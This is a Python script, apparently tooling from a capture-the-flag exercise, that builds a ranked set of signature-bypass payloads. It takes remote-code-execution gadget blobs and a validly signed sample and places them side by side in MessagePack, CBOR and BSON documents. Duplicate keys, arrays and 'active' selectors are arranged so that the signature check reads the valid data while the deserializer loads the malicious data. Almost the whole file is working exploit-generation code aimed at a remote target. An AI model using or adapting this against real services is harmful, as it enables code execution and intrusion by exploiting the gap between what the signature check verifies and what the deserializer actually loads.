#!/usr/bin/env python3
"""Build a compact queue for binary-serialization inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import struct
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-binary-serial-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def msgpack_str(value: bytes) -> bytes:
    size = len(value)
    if size <= 31:
        return bytes([0xA0 | size]) + value
    if size <= 0xFFFF:
        return b"\xDA" + struct.pack(">H", size) + value
    return b"\xDB" + struct.pack(">I", size) + value


def msgpack_bin(value: bytes) -> bytes:
    size = len(value)
    if size <= 0xFF:
        return b"\xC4" + struct.pack(">B", size) + value
    if size <= 0xFFFF:
        return b"\xC5" + struct.pack(">H", size) + value
    return b"\xC6" + struct.pack(">I", size) + value


def msgpack_array(values: list[bytes]) -> bytes:
    size = len(values)
    if size <= 15:
        return bytes([0x90 | size]) + b"".join(values)
    return b"\xDC" + struct.pack(">H", size) + b"".join(values)


def msgpack_map(pairs: list[tuple[bytes, bytes]]) -> bytes:
    size = len(pairs)
    prefix = bytes([0x80 | size]) if size <= 15 else b"\xDE" + struct.pack(">H", size)
    return prefix + b"".join(msgpack_str(key) + value for key, value in pairs)


def cbor_len(major: int, size: int) -> bytes:
    base = major << 5
    if size < 24:
        return bytes([base | size])
    if size <= 0xFF:
        return bytes([base | 24, size])
    if size <= 0xFFFF:
        return bytes([base | 25]) + struct.pack(">H", size)
    return bytes([base | 26]) + struct.pack(">I", size)


def cbor_text(value: bytes) -> bytes:
    return cbor_len(3, len(value)) + value


def cbor_bytes(value: bytes) -> bytes:
    return cbor_len(2, len(value)) + value


def cbor_array(values: list[bytes]) -> bytes:
    return cbor_len(4, len(values)) + b"".join(values)


def cbor_map(pairs: list[tuple[bytes, bytes]]) -> bytes:
    return cbor_len(5, len(pairs)) + b"".join(cbor_text(key) + value for key, value in pairs)


def bson_cstring(key: bytes) -> bytes:
    return key.replace(b"\x00", b"_") + b"\x00"


def bson_string_element(key: bytes, value: bytes) -> bytes:
    return b"\x02" + bson_cstring(key) + struct.pack("<I", len(value) + 1) + value + b"\x00"


def bson_binary_element(key: bytes, value: bytes) -> bytes:
    return b"\x05" + bson_cstring(key) + struct.pack("<I", len(value)) + b"\x00" + value


def bson_doc(elements: list[bytes]) -> bytes:
    body = b"".join(elements) + b"\x00"
    return struct.pack("<I", len(body) + 4) + body


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    family = str(rec.get("binary_family", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern:
        value += 35
    if family in {"msgpack", "cbor"}:
        value += 25
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 20
    value -= int(rec.get("body_len", 0)) // 650
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"family:{rec.get('binary_family')}",
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"value_type:{rec.get('value_type')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    rows: list[tuple[str, str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    for fieldset, payload_key, digest_key in fieldsets:
        msg_valid_map = msgpack_map([(payload_key, msgpack_str(valid_b64)), (digest_key, msgpack_str(valid_digest))])
        msg_rce_map = msgpack_map([(payload_key, msgpack_str(rce_b64)), (digest_key, msgpack_str(valid_digest))])
        rows.extend(
            [
                (
                    "msgpack",
                    "msgpack_duplicate_text_valid_then_rce",
                    fieldset,
                    "text",
                    msgpack_map(
                        [
                            (payload_key, msgpack_str(valid_b64)),
                            (digest_key, msgpack_str(valid_digest)),
                            (payload_key, msgpack_str(rce_b64)),
                            (digest_key, msgpack_str(valid_digest)),
                        ]
                    ),
                ),
                (
                    "msgpack",
                    "msgpack_duplicate_text_rce_then_valid",
                    fieldset,
                    "text",
                    msgpack_map(
                        [
                            (payload_key, msgpack_str(rce_b64)),
                            (digest_key, msgpack_str(valid_digest)),
                            (payload_key, msgpack_str(valid_b64)),
                            (digest_key, msgpack_str(valid_digest)),
                        ]
                    ),
                ),
                (
                    "msgpack",
                    "msgpack_duplicate_bin_valid_then_rce",
                    fieldset,
                    "bin",
                    msgpack_map(
                        [
                            (payload_key, msgpack_bin(valid_b64)),
                            (digest_key, msgpack_str(valid_digest)),
                            (payload_key, msgpack_bin(rce_b64)),
                            (digest_key, msgpack_str(valid_digest)),
                        ]
                    ),
                ),
                ("msgpack", "msgpack_array_valid_then_rce", fieldset, "map", msgpack_array([msg_valid_map, msg_rce_map])),
                ("msgpack", "msgpack_array_rce_then_valid", fieldset, "map", msgpack_array([msg_rce_map, msg_valid_map])),
                (
                    "msgpack",
                    "msgpack_active_next",
                    fieldset,
                    "map",
                    msgpack_map([(b"current", msg_valid_map), (b"next", msg_rce_map), (b"active", msgpack_str(b"next"))]),
                ),
                (
                    "msgpack",
                    "msgpack_active_current",
                    fieldset,
                    "map",
                    msgpack_map([(b"next", msg_rce_map), (b"current", msg_valid_map), (b"active", msgpack_str(b"current"))]),
                ),
            ]
        )

        cbor_valid_map = cbor_map([(payload_key, cbor_text(valid_b64)), (digest_key, cbor_text(valid_digest))])
        cbor_rce_map = cbor_map([(payload_key, cbor_text(rce_b64)), (digest_key, cbor_text(valid_digest))])
        rows.extend(
            [
                (
                    "cbor",
                    "cbor_duplicate_text_valid_then_rce",
                    fieldset,
                    "text",
                    cbor_map(
                        [
                            (payload_key, cbor_text(valid_b64)),
                            (digest_key, cbor_text(valid_digest)),
                            (payload_key, cbor_text(rce_b64)),
                            (digest_key, cbor_text(valid_digest)),
                        ]
                    ),
                ),
                (
                    "cbor",
                    "cbor_duplicate_text_rce_then_valid",
                    fieldset,
                    "text",
                    cbor_map(
                        [
                            (payload_key, cbor_text(rce_b64)),
                            (digest_key, cbor_text(valid_digest)),
                            (payload_key, cbor_text(valid_b64)),
                            (digest_key, cbor_text(valid_digest)),
                        ]
                    ),
                ),
                (
                    "cbor",
                    "cbor_duplicate_bytes_valid_then_rce",
                    fieldset,
                    "bytes",
                    cbor_map(
                        [
                            (payload_key, cbor_bytes(valid_b64)),
                            (digest_key, cbor_text(valid_digest)),
                            (payload_key, cbor_bytes(rce_b64)),
                            (digest_key, cbor_text(valid_digest)),
                        ]
                    ),
                ),
                ("cbor", "cbor_array_valid_then_rce", fieldset, "map", cbor_array([cbor_valid_map, cbor_rce_map])),
                ("cbor", "cbor_array_rce_then_valid", fieldset, "map", cbor_array([cbor_rce_map, cbor_valid_map])),
                (
                    "cbor",
                    "cbor_active_next",
                    fieldset,
                    "map",
                    cbor_map([(b"current", cbor_valid_map), (b"next", cbor_rce_map), (b"active", cbor_text(b"next"))]),
                ),
                (
                    "cbor",
                    "cbor_active_current",
                    fieldset,
                    "map",
                    cbor_map([(b"next", cbor_rce_map), (b"current", cbor_valid_map), (b"active", cbor_text(b"current"))]),
                ),
            ]
        )

        bson_valid = [
            bson_string_element(payload_key, valid_b64),
            bson_string_element(digest_key, valid_digest),
        ]
        bson_rce = [
            bson_string_element(payload_key, rce_b64),
            bson_string_element(digest_key, valid_digest),
        ]
        rows.extend(
            [
                ("bson", "bson_duplicate_string_valid_then_rce", fieldset, "string", bson_doc(bson_valid + bson_rce)),
                ("bson", "bson_duplicate_string_rce_then_valid", fieldset, "string", bson_doc(bson_rce + bson_valid)),
                (
                    "bson",
                    "bson_duplicate_binary_valid_then_rce",
                    fieldset,
                    "binary",
                    bson_doc(
                        [
                            bson_binary_element(payload_key, valid_b64),
                            bson_string_element(digest_key, valid_digest),
                            bson_binary_element(payload_key, rce_b64),
                            bson_string_element(digest_key, valid_digest),
                        ]
                    ),
                ),
            ]
        )

    rows.extend(
        [
            ("msgpack", "msgpack_full_inner_array_valid_then_rce", "inner", "text", msgpack_array([msgpack_str(valid_inner), msgpack_str(rce_inner)])),
            ("msgpack", "msgpack_full_inner_array_rce_then_valid", "inner", "text", msgpack_array([msgpack_str(rce_inner), msgpack_str(valid_inner)])),
            (
                "msgpack",
                "msgpack_full_inner_duplicate_valid_then_rce",
                "inner",
                "text",
                msgpack_map([(b"inner", msgpack_str(valid_inner)), (b"inner", msgpack_str(rce_inner))]),
            ),
            (
                "msgpack",
                "msgpack_full_inner_duplicate_rce_then_valid",
                "inner",
                "text",
                msgpack_map([(b"inner", msgpack_str(rce_inner)), (b"inner", msgpack_str(valid_inner))]),
            ),
            ("cbor", "cbor_full_inner_array_valid_then_rce", "inner", "text", cbor_array([cbor_text(valid_inner), cbor_text(rce_inner)])),
            ("cbor", "cbor_full_inner_array_rce_then_valid", "inner", "text", cbor_array([cbor_text(rce_inner), cbor_text(valid_inner)])),
            (
                "cbor",
                "cbor_full_inner_duplicate_valid_then_rce",
                "inner",
                "text",
                cbor_map([(b"inner", cbor_text(valid_inner)), (b"inner", cbor_text(rce_inner))]),
            ),
            (
                "cbor",
                "cbor_full_inner_duplicate_rce_then_valid",
                "inner",
                "text",
                cbor_map([(b"inner", cbor_text(rce_inner)), (b"inner", cbor_text(valid_inner))]),
            ),
            (
                "bson",
                "bson_full_inner_duplicate_valid_then_rce",
                "inner",
                "string",
                bson_doc([bson_string_element(b"inner", valid_inner), bson_string_element(b"inner", rce_inner)]),
            ),
            (
                "bson",
                "bson_full_inner_duplicate_rce_then_valid",
                "inner",
                "string",
                bson_doc([bson_string_element(b"inner", rce_inner), bson_string_element(b"inner", valid_inner)]),
            ),
            (
                "bson",
                "bson_full_inner_binary_valid_then_rce",
                "inner",
                "binary",
                bson_doc([bson_binary_element(b"inner", valid_inner), bson_binary_element(b"inner", rce_inner)]),
            ),
            (
                "bson",
                "bson_full_inner_binary_rce_then_valid",
                "inner",
                "binary",
                bson_doc([bson_binary_element(b"inner", rce_inner), bson_binary_element(b"inner", valid_inner)]),
            ),
        ]
    )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for binary_family, pattern_name, fieldset, value_type, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_{binary_family}_{pattern_name}_{fieldset}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_binary_serial",
                    "rce_variant": variant_name,
                    "binary_family": binary_family,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "value_type": value_type,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE base64 are encoded as MessagePack, CBOR, or BSON-like binary documents to target binary deserializer selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_binary_serial_rank"] = idx
        rec["inner_binary_serial_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "binary_families": {}, "value_types": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("binary_families", str(rec.get("binary_family"))),
            ("value_types", str(rec.get("value_type"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key] = counts[bucket].get(key, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
